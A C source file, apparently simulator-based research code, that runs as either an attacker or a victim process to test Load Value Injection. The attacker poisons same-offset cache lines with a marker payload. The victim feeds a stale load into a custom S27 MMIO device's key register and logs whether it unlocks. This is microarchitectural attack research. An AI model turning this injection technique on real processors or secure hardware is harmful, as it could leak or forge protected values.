///home/dangbh/Desktop/lfb_lvi/prog/s27_lvi_prog.c
#define _GNU_SOURCE
#include <assert.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <unistd.h>
#include <stdio.h>

#define PAGE_SZ            4096UL
#define LINE_SZ            64UL
#define TARGET_OFF12       0x80UL
#define EPOCH_PAGE_BASE    0x40000000ULL

#define ATTACK_PAGES       4
#define VICTIM_PAGES       2
#define EVICT_BYTES        (64 * 1024)

#define MAX_ATTACK_EPOCH   128
#define MAX_VICTIM_ITERS   32

#define S27_MMIO_BASE      0x60000000UL
#define S27_REG_CTRL       0x00
#define S27_REG_RST        0x04
#define S27_REG_DONE       0x18
#define S27_REG_OUT0       0x1C
#define S27_REG_UNLOCK_NOW 0x20
#define S27_REG_UNLOCK_EVR 0x24
#define S27_REG_WCNT       0x28
#define S27_REG_LASTKEY    0x2C

#define G0_VAL             1
#define G1_VAL             0
#define G2_VAL             1
#define G3_VAL             0

static volatile uint64_t g_sink = 0;

static void emit_all(const char *buf, size_t len)
{
    size_t off = 0;
    while (off < len) {
        ssize_t n = write(2, buf + off, len - off);
        if (n <= 0)
            return;
        off += (size_t)n;
    }
}

static char *append_cstr(char *p, const char *s)
{
    while (*s) *p++ = *s++;
    return p;
}

static char *append_u64_dec(char *p, uint64_t x)
{
    char tmp[32];
    int n = 0;

    if (x == 0) {
        *p++ = '0';
        return p;
    }

    while (x > 0) {
        tmp[n++] = (char)('0' + (x % 10));
        x /= 10;
    }
    while (n--) {
        *p++ = tmp[n];
    }
    return p;
}

static char hex_digit(unsigned x)
{
    return (x < 10) ? (char)('0' + x) : (char)('a' + (x - 10));
}

static char *append_u64_hex16(char *p, uint64_t x)
{
    for (int i = 15; i >= 0; --i) {
        unsigned nib = (unsigned)((x >> (i * 4)) & 0xf);
        *p++ = hex_digit(nib);
    }
    return p;
}

static char *append_u32_hex8(char *p, uint32_t x)
{
    for (int i = 7; i >= 0; --i) {
        unsigned nib = (unsigned)((x >> (i * 4)) & 0xf);
        *p++ = hex_digit(nib);
    }
    return p;
}

static void log_literal(const char *s)
{
    emit_all(s, strlen(s));
}

static void log_attacker(uint64_t epoch, uint64_t sink)
{
    char buf[128];
    char *p = buf;
    p = append_cstr(p, "[A] epoch=");
    p = append_u64_dec(p, epoch);
    p = append_cstr(p, " sink=");
    p = append_u64_dec(p, sink);
    *p++ = '\n';
    emit_all(buf, (size_t)(p - buf));
}

static void log_victim(uint64_t iter,
                       uint64_t loaded,
                       uint32_t done,
                       uint32_t out0,
                       uint32_t unlock_now,
                       uint32_t unlock_ever,
                       uint32_t wcnt,
                       uint32_t last_key)
{
    char buf[256];
    char *p = buf;
    p = append_cstr(p, "[B] iter=");
    p = append_u64_dec(p, iter);
    p = append_cstr(p, " loaded=0x");
    p = append_u64_hex16(p, loaded);
    p = append_cstr(p, " done=");
    p = append_u64_dec(p, done);
    p = append_cstr(p, " out0=0x");
    p = append_u32_hex8(p, out0);
    p = append_cstr(p, " unlock_now=");
    p = append_u64_dec(p, unlock_now);
    p = append_cstr(p, " unlock_ever=");
    p = append_u64_dec(p, unlock_ever);
    p = append_cstr(p, " wcnt=");
    p = append_u64_dec(p, wcnt);
    p = append_cstr(p, " last_key=0x");
    p = append_u32_hex8(p, last_key);
    *p++ = '\n';
    emit_all(buf, (size_t)(p - buf));
}

static void *must_mmap(void *addr, size_t len, int prot, int flags, int fd, off_t off)
{
    void *p = mmap(addr, len, prot, flags, fd, off);
    if (p == MAP_FAILED) {
        perror("mmap");
        exit(1);
    }
    return p;
}

static volatile uint64_t *map_epoch_page(void)
{
    void *p = must_mmap((void *)EPOCH_PAGE_BASE, PAGE_SZ,
                        PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED,
                        -1, 0);
    if ((uintptr_t)p != EPOCH_PAGE_BASE) {
        log_literal("epoch page mapped at unexpected addr\n");
        exit(1);
    }
    return (volatile uint64_t *)p;
}

static uint8_t *alloc_region_pages(size_t pages)
{
    size_t bytes = pages * PAGE_SZ;
    uint8_t *buf = (uint8_t *)must_mmap(NULL, bytes,
                                        PROT_READ | PROT_WRITE,
                                        MAP_PRIVATE | MAP_ANONYMOUS,
                                        -1, 0);
    memset(buf, 0, bytes);
    return buf;
}

static void touch_evict(uint8_t *buf, size_t bytes)
{
    for (size_t i = 0; i < bytes; i += LINE_SZ) {
        buf[i] ^= 1;
    }
    asm volatile("mfence" ::: "memory");
}

static __attribute__((noinline))
uint64_t target_load(volatile uint64_t *p)
{
    asm volatile("" ::: "memory");
    uint64_t x = *p;
    asm volatile("" : : "r"(x) : "memory");
    return x;
}

static __attribute__((noinline))
void epoch_store(volatile uint64_t *epoch_ptr, uint64_t epoch)
{
    *epoch_ptr = epoch;
    asm volatile("mfence" ::: "memory");
}

static uint64_t poison_payload(uint64_t round)
{
    uint64_t lo = (uint32_t)((round << 8) | 0x1u);
    return (0xdeadbeefULL << 32) | lo;
}

static uint64_t benign_last_round_mem(uint64_t round)
{
    uint64_t lo = (uint32_t)((round << 8) & ~0x1u);
    return (0x22222222ULL << 32) | lo;
}

static inline uint32_t pack_ctrl(uint8_t key, int g0, int g1, int g2, int g3, int start)
{
    return ((uint32_t)key) |
           ((uint32_t)(g0 & 1) << 8) |
           ((uint32_t)(g1 & 1) << 9) |
           ((uint32_t)(g2 & 1) << 10) |
           ((uint32_t)(g3 & 1) << 11) |
           ((uint32_t)(start & 1) << 12);
}

static inline void mmio_write32(uintptr_t base, uint32_t off, uint32_t val)
{
    volatile uint32_t *p = (volatile uint32_t *)(base + off);
    *p = val;
    asm volatile("mfence" ::: "memory");
}

static inline uint32_t mmio_read32(uintptr_t base, uint32_t off)
{
    volatile uint32_t *p = (volatile uint32_t *)(base + off);
    uint32_t v = *p;
    asm volatile("" : : "r"(v) : "memory");
    return v;
}

static void run_attacker(void)
{
    volatile uint64_t *epochp = map_epoch_page();

    uint8_t *attack_buf = alloc_region_pages(ATTACK_PAGES);
    uint8_t *evict_buf  = alloc_region_pages(EVICT_BYTES / PAGE_SZ);

    volatile uint64_t *lines[ATTACK_PAGES];
    for (size_t i = 0; i < ATTACK_PAGES; ++i) {
        lines[i] = (volatile uint64_t *)(attack_buf + i * PAGE_SZ + TARGET_OFF12);
    }

    for (uint64_t epoch = 1; epoch <= MAX_ATTACK_EPOCH; ++epoch) {
        epoch_store(epochp, epoch);

        uint64_t pay = poison_payload(epoch);
        for (size_t i = 0; i < ATTACK_PAGES; ++i) {
            lines[i][0] = pay;
        }
        asm volatile("mfence" ::: "memory");

        touch_evict(evict_buf, EVICT_BYTES);

        for (size_t i = 0; i < ATTACK_PAGES; ++i) {
            g_sink ^= target_load(lines[i]);
        }

        for (volatile int spin = 0; spin < 800; ++spin) {
            asm volatile("" ::: "memory");
        }

        if ((epoch & 0x7) == 0) {
            log_attacker(epoch, g_sink);
        }
    }

    log_literal("[A] done\n");
}

static void run_victim(void)
{
    const uint8_t key1 = 0x63;
    const uint8_t key2 = 0xBF;
    const uint8_t hold = 0x2F;

    uint8_t *victim_buf = alloc_region_pages(VICTIM_PAGES);
    uint8_t *evict_buf  = alloc_region_pages(EVICT_BYTES / PAGE_SZ);

    volatile uint64_t *last_round_ptr =
        (volatile uint64_t *)(victim_buf + 0 * PAGE_SZ + TARGET_OFF12);

    uint64_t unlocked = 0, locked = 0;

    for (uint64_t iter = 0; iter < MAX_VICTIM_ITERS; ++iter) {
        *last_round_ptr = benign_last_round_mem(iter);
        asm volatile("mfence" ::: "memory");

        touch_evict(evict_buf, EVICT_BYTES);

        mmio_write32(S27_MMIO_BASE, S27_REG_RST, 1);

        mmio_write32(S27_MMIO_BASE, S27_REG_CTRL,
                     pack_ctrl(key1, G0_VAL, G1_VAL, G2_VAL, G3_VAL, 1));

        mmio_write32(S27_MMIO_BASE, S27_REG_CTRL,
                     pack_ctrl(key2, G0_VAL, G1_VAL, G2_VAL, G3_VAL, 0));

        uint64_t loaded = target_load(last_round_ptr);

        mmio_write32(S27_MMIO_BASE, S27_REG_CTRL,
                     pack_ctrl((uint8_t)loaded, G0_VAL, G1_VAL, G2_VAL, G3_VAL, 0));

        mmio_write32(S27_MMIO_BASE, S27_REG_CTRL,
                     pack_ctrl(hold, G0_VAL, G1_VAL, G2_VAL, G3_VAL, 0));

        uint32_t done       = mmio_read32(S27_MMIO_BASE, S27_REG_DONE);
        uint32_t out0       = mmio_read32(S27_MMIO_BASE, S27_REG_OUT0);
        uint32_t unlock_now = mmio_read32(S27_MMIO_BASE, S27_REG_UNLOCK_NOW);
        uint32_t unlock_evr = mmio_read32(S27_MMIO_BASE, S27_REG_UNLOCK_EVR);
        uint32_t wcnt       = mmio_read32(S27_MMIO_BASE, S27_REG_WCNT);
        uint32_t last_key   = mmio_read32(S27_MMIO_BASE, S27_REG_LASTKEY);

        if (unlock_evr) unlocked++;
        else            locked++;

        if ((iter & 0x3) == 0) {
            log_victim(iter, loaded, done, out0, unlock_now, unlock_evr, wcnt, last_key);
        }
    }

    log_literal("[B] done\n");
}

int main(int argc, char **argv)
{
    if (argc < 2) {
        log_literal("usage: s27_lvi_prog A|B\n");
        return 1;
    }

    if (argv[1][0] == 'A') {
        run_attacker();
    } else if (argv[1][0] == 'B') {
        run_victim();
    } else {
        log_literal("unknown role\n");
        return 1;
    }
    return 0;
}